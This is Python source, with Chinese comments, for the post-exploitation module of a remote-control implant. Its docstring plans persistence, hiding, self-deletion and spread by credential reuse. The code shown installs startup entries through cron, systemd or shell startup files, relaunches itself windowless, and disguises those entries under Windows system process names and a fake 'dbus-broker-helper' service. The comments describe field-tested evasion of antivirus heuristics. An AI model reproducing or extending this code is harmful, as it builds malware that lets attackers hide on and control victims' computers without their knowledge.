# -*- coding: utf-8 -*-
"""植入体后渗透能力公共状态/辅助函数（1.1.2 自 ops.py 拆出）。

（原 ops.py 模块文档见下，保留作背景）

植入体后渗透能力模块。

把「持久化 / 隐藏 / 自毁 / 传播」从 agent.py 里拆出来，理由是：
    * agent.py 已经承担协议与传输，再塞这些会让单文件超过可读阈值
    * 这些能力与平台强相关（Windows / Linux / macOS 三套分支），
      独立成模块后便于逐平台替换实现

设计取向（对标主流 C2 的取舍）
    * 持久化：CS 只有一种（服务/注册表），Sliver 提供多种。这里做
      「多手法 + 自动择优 + 可指定」，并全部登记到 _PERSIST_MARKS，
      自毁时能精确回滚，不留残渣。
    * 隐藏：不做 rootkit 级别（要驱动签名，代价过高），走
      「迁移到用户级隐藏目录 + 文件属性 hidden/system + 伪装名」，
      对普通用户与大部分巡检脚本已经足够。
    * 自毁：先清持久化、再延迟删自身（进程占用中的文件 Windows
      不允许直接删，必须借 cmd 的 ping 延时错开），最后退出。
    * 传播：只做「目标机已在本机可达范围内」的动作，不做任何
      漏洞利用，扫描 + 凭据复用 + 远程计划任务是唯一路径。
"""

import base64
import json
import os
import random
import shutil
import socket
import subprocess
import sys
import threading
import time

# ---------------------------------------------------------------- 常量 --
_PERSIST_MARKS = os.path.join(os.path.expanduser("~"), ".yj_persist.json")
_IS_WIN = os.name == "nt"
_IS_MAC = sys.platform == "darwin"

# 当前 build_id（cfg 里的 base64 字符串）。由 agent 启动时调
# set_build_id() 注入，用于把「全机单例」的持久化台账与隐藏副本名
# 按 build 隔离。空串 = 未注入，退化为旧行为。
_BUILD_ID = ""


# ============================================================ 工具函数 ====
def _bid_tag():
    """当前 build 的短标签，用于把全机单例资源按 build 隔离。

    cfg["build_id"] 是 base64 字符串；这里统一成 sha256 前 16 位，
    既避开 base64 里的 `/`、`+` 在文件名/锁名中非法的问题
    （实测踩过：/tmp/yitian_lWpF8IV/A/Or9YqJ.lock 直接 FileNotFoundError），
    也保证同一 build 稳定映射到同一个值。

    值由 agent 启动时通过 set_build_id() 注入（避免 ops 反向 import
    agent 造成循环依赖）；拿不到时返回 "default"，保持旧行为，
    不影响未传 cfg 的兼容调用点（`python3 yj.py` 直跑、单元测试）。
    """
    bid = _BUILD_ID
    if not bid:
        bid = os.environ.get("YJ_BID", "") or ""
    if not bid:
        return "default"
    import hashlib as _hl
    return _hl.sha256(bid.encode("utf-8", "surrogatepass")).hexdigest()[:16]


def set_build_id(bid):
    """由 agent 在启动时注入 build_id（cfg 里的 base64 字符串）。"""
    global _BUILD_ID
    _BUILD_ID = bid or ""
    # 同时写进环境变量：hide_and_relocate 之后 execv 出去的子进程
    # 会重新 import ops，模块级变量丢失，靠环境变量续命。
    try:
        if _BUILD_ID:
            os.environ["YJ_BID"] = _BUILD_ID
    except Exception:
        pass
def _run(argv, timeout=15, **kw):
    """静默执行子进程，返回 (rc, stdout+stderr)。失败不抛。"""
    try:
        p = subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                           timeout=timeout, **kw)
        return p.returncode, p.stdout.decode("utf-8", "replace")
    except Exception as exc:
        return -1, "%s: %s" % (type(exc).__name__, exc)


def _self_paths():
    """返回 (解释器, 脚本绝对路径)。

    加壳样本运行时，真实脚本会被解压到临时目录，sys.argv[0] 指向
    那个临时的 __main__.py。持久化若写成临时路径，重启后必然失效。
    因此 stub 会通过环境变量 YJ_SELF 传入外层真实路径，这里优先采用。

    回退顺序（缺一不可）：
        1. YJ_SELF        ，stub 注入的外层真实路径
        2. sys.argv[0]    ，当前进程真正在跑的那个文件。必须排在台账
                              前面：多 build 共存时台账可能属于旧 build，
                              优先读它会把自己持久化成别人的路径（实测：
                              systemd unit 一直指向上一版已删的副本）
        3. marks["hide"]  ，hide 之后原路径已被删除，argv[0] 指向的文件
                              不再存在，此时才回落到台账里登记的隐藏副本
    """
    # PyInstaller 产物：sys.executable 就是 exe 本身，argv[0] 也是它，
    # 不需要解释器，也不需要第二个参数。这是最理想的形态。
    if getattr(sys, "frozen", False):
        return sys.executable, os.path.abspath(sys.executable)

    exe = sys.executable
    script = os.environ.get("YJ_SELF", "").strip()
    if script and os.path.exists(script):
        return exe, os.path.abspath(script)
    argv0 = os.path.abspath(sys.argv[0]) if sys.argv and sys.argv[0] else ""
    # `python3 -` 管道执行时 argv[0] 是 "-"，不能当路径用
    if argv0 and argv0 not in ("-",) and os.path.isfile(argv0):
        return exe, argv0
    hp = (_load_marks().get("hide") or {}).get("path") or ""
    if hp and os.path.exists(hp):
        return exe, os.path.abspath(hp)
    return exe, argv0


def _launch_cmd():
    """拼出「如何重新拉起自己」的完整命令行。"""
    if getattr(sys, "frozen", False):
        # exe 自包含，命令行就是它自己的路径
        return '"%s"' % os.path.abspath(sys.executable)
    exe, script = _self_paths()
    if not script:
        return '"%s"' % exe
    # pythonw 更隐蔽：无控制台窗口
    if _IS_WIN and exe.lower().endswith("python.exe"):
        alt = exe[:-10] + "pythonw.exe"
        if os.path.exists(alt):
            exe = alt
    return '"%s" "%s"' % (exe, script)


def _mark(kind, value):
    """登记一条持久化痕迹，供自毁回滚。"""
    tag = _bid_tag()
    data = _raw_marks()
    if data.get("build", "") != tag:
        # 台账属于别的 build，整份换掉，不做合并。
        #
        # 合并会让两个 build 的自启动项互相覆盖，两边的看护线程还会各自
        # 补装，形成每 2~3 分钟一次的写盘拉锯。
        # 语义取「最后一个落地的 build 独占这台机器的持久化」，
        # 旧 build 只在内存里活到重启为止。
        data = {}
    data["build"] = tag
    data[kind] = value
    try:
        with open(_PERSIST_MARKS, "w", encoding="utf-8") as fh:
            json.dump(data, fh)
    except Exception:
        pass


def _raw_marks():
    """读台账原文，不做 build 归属过滤。仅供 _mark 写入时使用。"""
    try:
        with open(_PERSIST_MARKS, "r", encoding="utf-8") as fh:
            d = json.load(fh)
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def _load_marks():
    """读本 build 的台账；属于别的 build 的一律当作不存在。

    为什么必须按 build 隔离（实测复现的真实故障）：
        台账文件原本是全机单例，只有一份。第一个 build 上线并 hide 之后，
        台账里记着 hide.path 与 systemd.unit。第二个 build 投到同一台
        机器时，`already_resident()` 读到第一份台账、看到那个隐藏副本
        文件确实存在，于是判定「本机已驻留，跳过 hide/persist」。

        后果是第二个 build 完全不做 hide、不重写 unit
        systemd 单元仍然指向第一个 build 的隐藏副本。等那个副本被
        清理工具删掉（或人工清场），unit 就成了指向不存在文件的空壳，
        每次开机 systemd 启动即失败。表现就是用户看到的：
        「载荷下线了，而且连重启都没有」。

        按 build 隔离之后，每个 build 只认自己的台账，新 build 一定会
        自己完成 hide + persist，unit 指向自己那份副本。
    """
    data = _raw_marks()
    if not data:
        return {}
    if data.get("build", "") != _bid_tag():
        return {}
    return data


# ========================================================== 持久化安装 ====
def _have(cmd):
    """命令是否可执行。Linux 精简镜像经常连 crontab 都没有。"""
    try:
        return shutil.which(cmd) is not None
    except Exception:
        return False


def _pick_auto_method():
    """按「真能用」择优，而不是按平台硬编码。

    原实现 Linux 一律返回 cron，但最小化镜像（Alpine / 容器基础镜像 /
    debian-slim）通常不带 crontab；此时 _persist_cron 里 Popen 抛
    FileNotFoundError，异常被 except 吞掉后仍返回「已写入 crontab @reboot」
   ，操作员以为装上了，重启后样本根本没起来。实测已在远端复现。

    择优顺序（都是用户态、无需 root）：
        cron      → 有 crontab 且 cron 守护在跑，最通用
        systemd   → 有 systemctl --user，开机自启 + Restart=always 自愈
        shellrc   → 最后兜底：写 ~/.bashrc / ~/.profile，登录即拉起
    """
    if _have("crontab"):
        return "cron"
    if _have("systemctl"):
        # 有 systemctl 不代表 user 实例可用（容器里常见），但 persist()
        # 内部会尝试并在失败时回落到 shellrc，这里只做初筛。
        return "systemd"
    return "shellrc"


# 启动项名字池。
#
# 启动项名字按 build_id 派生，取一批「像某个软件的正常子组件」的形态。
# 不用固定名：伪装成系统安全组件会被国产安全软件的启发式规则直接命中；
# 固定名还会让多个载荷互相覆盖对方的启动项。
_RUN_NAME_POOL = [
    "ctfmon", "RuntimeBroker", "dllhost", "sihost", "ShellExperience",
    "TextInputHost", "StartMenuExperience", "AppResolver", "SearchProtocol",
    "WUDFHost", "TaskHostW", "fontdrvhost",
]


def _running_unit_target():
    """systemd 当前**实际加载**的 ExecStart 最后一个参数（脚本路径）。

    与 _unit_exec_target 的区别：那个读磁盘上的 unit 文件，这个问
    systemd 运行时。hide_and_relocate 的 in-place 分支会先 unpersist()
    删掉 unit 文件再 persist() 重写，中间磁盘上是空的，读文件拿不到
    旧值，读 systemd 运行时才有。

    `systemctl show -p ExecStart` 的输出形如：
        ExecStart={ path=/usr/bin/python3 ; argv[]=/usr/bin/python3 /root/x.pyz ; ... }
    取 argv[] 里最后一个 token。
    """
    rc, o = _run(["systemctl", "--user", "show", "dbus-broker-helper",
                  "-p", "ExecStart", "--value"])
    if rc != 0 or not o:
        return ""
    if "argv[]=" in o:
        seg = o.split("argv[]=", 1)[1]
        seg = seg.split(";", 1)[0]
        parts = seg.split()
        if parts:
            return parts[-1]
    return ""


def _unit_exec_target(unit_path):
    """从 unit 文件里解出 ExecStart 最后一个参数（真正被执行的文件）。

    例：ExecStart="/usr/bin/python3" "/root/.cache/fontconfig/x.pyz"
    -> 返回 "/root/.cache/fontconfig/x.pyz"

    用来判断 unit 是否还「有血有肉」：文件在但目标副本没了，等于装了个
    空壳，开机启动必然失败。只看 unit 存在会误判成健康（实测踩过）。
    """
    try:
        with open(unit_path, "r", errors="replace") as fh:
            for line in fh:
                s = line.strip()
                if not s.startswith("ExecStart="):
                    continue
                rest = s.split("=", 1)[1].strip()
                parts = rest.replace('"', " ").split()
                if not parts:
                    return ""
                # 有解释器时最后一个参数才是脚本；直接执行时第一个就是它
                return parts[-1]
    except Exception:
        return ""
    return ""


def update_target():
    """F1：返回热更新应替换的持久化目标文件；无持久化时回退当前脚本。"""
    if getattr(sys, "frozen", False):
        return os.path.abspath(sys.executable)
    marks = _load_marks()
    sd = marks.get("systemd") if isinstance(marks.get("systemd"), dict) else {}
    unit = sd.get("unit") or ""
    if unit and os.path.isfile(unit):
        t = _unit_exec_target(unit)
        if t and os.path.isfile(t):
            return os.path.abspath(t)
    if os.name != "nt":
        try:
            t = _running_unit_target()
            if t and os.path.isfile(t):
                return os.path.abspath(t)
        except Exception:
            pass
    for key in ("shellrc", "cron"):
        rec = marks.get(key) if isinstance(marks.get(key), dict) else {}
        line = str(rec.get("line") or "")
        parts = line.replace('"', " ").split()
        for tok in reversed(parts):
            if os.path.isfile(tok):
                return os.path.abspath(tok)
    return os.path.abspath(_self_paths()[1]) if _self_paths()[1] else ""
